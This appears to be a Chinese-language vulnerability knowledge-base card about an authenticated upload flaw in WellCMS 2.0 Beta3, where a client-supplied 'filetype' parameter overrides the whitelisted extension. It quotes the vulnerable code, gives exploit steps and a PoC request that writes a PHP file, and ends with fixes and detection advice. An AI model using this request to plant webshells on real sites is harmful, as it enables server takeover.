---
id: web-generic-file-upload-wellcms-attach-create-filetype-extension-override
title: WellCMS 后台上传：白名单只校验 name 后缀，图片转换分支用 filetype 参数覆盖落盘后缀 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: wellcms-attach-create-filetype-param-extension-override
tags:
- php
- file-upload
- cms
- parameter-tampering
- extension
- webshell
- authenticated
- rce
cve: []
severity: high
confidence: high
affected_versions: 2.0 Beta3
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1214
  verified_at: '2026-12-14T04:55:46+08:00'
  notes: 已对照原文全文及全部5张图片核对（含03/04放大图）：POST body t=1&is_image=1&convert=1&filetype=php&name=xxx.jpg&data=data:image/jpeg;base64,PD9waHAgcGhwaW5mbygpOz8+，响应 url 为 ../upload/tmp/1_X2MSWVGY7CEPXMZ8.php，访问返回 phpinfo；白名单校验 name 后缀后图片转换分支以 filetype 覆盖落盘后缀的代码流与原文一致。affected_versions 2.0 Beta3 为原文标题明确标注。
url: /docs/web/generic/file-upload/web-generic-file-upload-wellcms-attach-create-filetype-extension-override/
draft: false
kb_aliases:
- WellCMS 任意文件上传
- filetype 参数改后缀
- attach.php create 上传
- 图片转换后缀覆盖
- 校验后缀与落盘后缀不一致
---

## 一句话结论

WellCMS 2.0 Beta3 后台附件上传接口 `route/attach.php`（`action=create`）先用 `name` 参数的后缀做白名单检查，但当 `t=1`、`convert=1`、`is_image=1`（CMS 图片转换分支）时，把最终落盘后缀直接替换为请求参数 `filetype`；攻击者传一个合法图片名（如 `x.jpg`）骗过白名单，同时把 `filetype` 设为 `php`，服务端即写出 `upload/tmp/<uid>_<随机串>.php`，访问即执行。

## 原理

- **参数与代码流**（原文摘录）：
  ```php
  $name = param('name');
  $data = param_base64('data');
  $filetype = param('filetype'); // 压缩图片后缀 jpeg jpg png等
  $ext = file_ext($name, 7);
  $filetypes = include APP_PATH . 'conf/attach.conf.php';
  if ($is_image == 1 && $mode == 1 && !in_array($ext, $filetypes['image'])) message(1, ...);
  if (!in_array($ext, $filetypes['all'])) {
      $ext = '_' . $ext;
  } else {
      // CMS上传图片
      $t == 1 AND $convert == 1 AND $is_image == 1 AND $ext = $filetype;
  }
  $tmpanme = $uid . '_' . xn_rand(15) . '.' . $ext;
  $tmpfile = $conf['upload_path'] . 'tmp/' . $tmpanme;
  file_put_contents($tmpfile, $data) OR message(1, ...);
  ```
- **校验对象与落盘对象不一致**：白名单 `in_array($ext, $filetypes['all'])` 检查的是从 `name` 解析出的后缀（攻击者用 `.jpg` 即可通过）；通过后，在图片转换分支里 `$ext` 被整体替换成客户端参数 `filetype`，随后直接拼接成最终文件名。检查的和写盘的不是同一个值。
- **`filetype` 的设计本意**：注释写明"压缩图片后缀 jpeg jpg png 等"，即图片转换后的输出格式；代码对它没有任何白名单或枚举校验，且与上传落盘共用 `$ext` 变量，导致"转换输出格式"变成"任意文件后缀"。
- **条件分支**：PHP 的 `AND` 短路链 `$t == 1 AND $convert == 1 AND $is_image == 1 AND $ext = $filetype;` 在三个条件都为真时才执行赋值；请求携带 `t=1`（CMS 上传，0 为 BBS）、`convert=1`、`is_image=1` 即可进入。`mode=1` 的主图分支只影响缩略图/SESSION 归属，非必需（`mode` 缺省 0 时前面的"主图必须为图片"检查也被跳过）。
- **内容载体**：`data` 参数经 `param_base64` 解码，请求里用 `data:image/jpeg;base64,<base64>` 形式的 data URI 承载；MIME 前缀只是载体，解码后的内容才是落盘内容（如 `<?php phpinfo();?>`）。
- **为什么可执行**：文件写入 `$conf['upload_path'].'tmp/'`，位于 Web 根内（如 `/yan/upload/tmp/`）；响应 `message(0, $attach)` 回显的 `url` 直接给出随机文件名，访问即由 PHP 解析执行。随机文件名不构成障碍，因为路径在响应里。
- **前置**：`user_login_check()` 要求登录；`empty($group['allowattach']) AND $gid != 1 AND message(2, '您无权上传')` 要求管理员（gid=1）或所在用户组允许附件，因此是后台/管理员场景的 getshell。

## 触发条件

- 目标为 WellCMS 2.0 Beta3（或同逻辑 `route/attach.php`），攻击者已取得可上传附件的后台会话（管理员或 allowattach 组）。
- 上传请求可控 `name`、`filetype`、`data`、`is_image`、`convert`、`t` 参数；`name` 的后缀在 `attach.conf.php` 的 `all` 白名单内（如 `.jpg`）。
- `upload/tmp/` 位于 Web 根内且 PHP 进程可写，Web 服务器按 `.php` 后缀解析该目录。
- `file_put_contents`、`base64_decode` 未被禁用。

## 利用步骤

1. 登录后台，进入内容编辑页，点击缩略图/图片上传位置，选择任意图片并抓取上传请求。
2. 在请求中把 `filetype` 改为 `php`，并确保 `t=1`、`convert=1`、`is_image=1`；`name` 保持合法图片名（如 `xxx.jpg`）以通过白名单。
3. 把 `data` 参数改为 `data:image/jpeg;base64,<PHP 代码的 base64>`（URL 编码后提交）。
4. 放行请求，响应 JSON 的 `url` 字段返回 `../upload/tmp/<uid>_<随机串>.php`。
5. 访问该路径（如 `/yan/upload/tmp/1_X2MSWVGY7CEPXMZ8.php`），确认代码执行；替换为功能更全的 webshell 后继续操作。

## PoC

```http
POST /yan/?attach-create-1.htm?t=1 HTTP/1.1
Host: target
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded

type=1&is_image=1&convert=1&filetype=php&name=xxx.jpg&data=data%3Aimage%2Fjpeg%3Bbase64%2CPD9waHAgcGhwaW5mbygpOz8%2B
```

`data` 解码后为 `<?php phpinfo();?>`。原文实测响应：

```json
{"code":0,"message":"Backstage=1","url":"..\/upload\/tmp\/1_X2MSWVGY7CEPXMZ8.php","orgfilename":"xxx.jpg","filetype":"image/php","filesize":18,...}
```

访问 `/yan/upload/tmp/1_X2MSWVGY7CEPXMZ8.php` 返回 PHP Version 7.2.1 的 phpinfo 页面，链闭合。

## 变体与关联

- **变体**：同类"校验用 A 参数、落盘用 B 参数"的上传实现，把 `filetype` 换成 `format`/`suffix`/`ext` 等命名同样成立；若转换分支对 `filetype` 做了图片枚举校验，则退化为普通白名单绕过问题。
- **关联卡**：[[web-generic-file-upload-filename-filepath-parameter-mismatch]]（filename 与 filePath 参数来源不一致，但发生在 WAF 与后端之间）；[[web-generic-file-upload-upload-allow-param-whitelist-bypass]]（请求参数直接改写白名单，属于白名单本身可控）；[[web-generic-file-upload-base64-data-uri-subtype-php-webshell]]（data URI MIME 子类型被当后缀，无需登录）。
- **版本边界**：原文只分析 2.0 Beta3；其他版本需核对 `attach.php` 中 `$ext = $filetype` 赋值链是否保留。

## 检测与防御

- **修复思路**：落盘后缀必须来自服务端映射（根据解码后图片的真实类型查表得到固定后缀），不得使用任何请求参数；`filetype` 只允许 `jpeg/jpg/png` 枚举值。
- **部署缓解**：上传目录（含 `tmp/`）禁止脚本解析——Nginx `location` 拒绝 `\.php$`、Apache `RemoveHandler`/`php_admin_flag engine off`、PHP-FPM `security.limit_extensions`；上传目录与站点分离到独立域名/存储。
- **检测**：监控 `upload/tmp/` 下出现 `.php` 等可执行后缀；审计 `attach.php` 中 `$ext` 的所有赋值来源；后台会话异常上传小体积"图片"后紧跟对该路径的访问。
- **权限侧**：该链需要后台会话，应限制后台暴露面（IP 白名单、强口令、二次认证），并审计管理员上传行为。
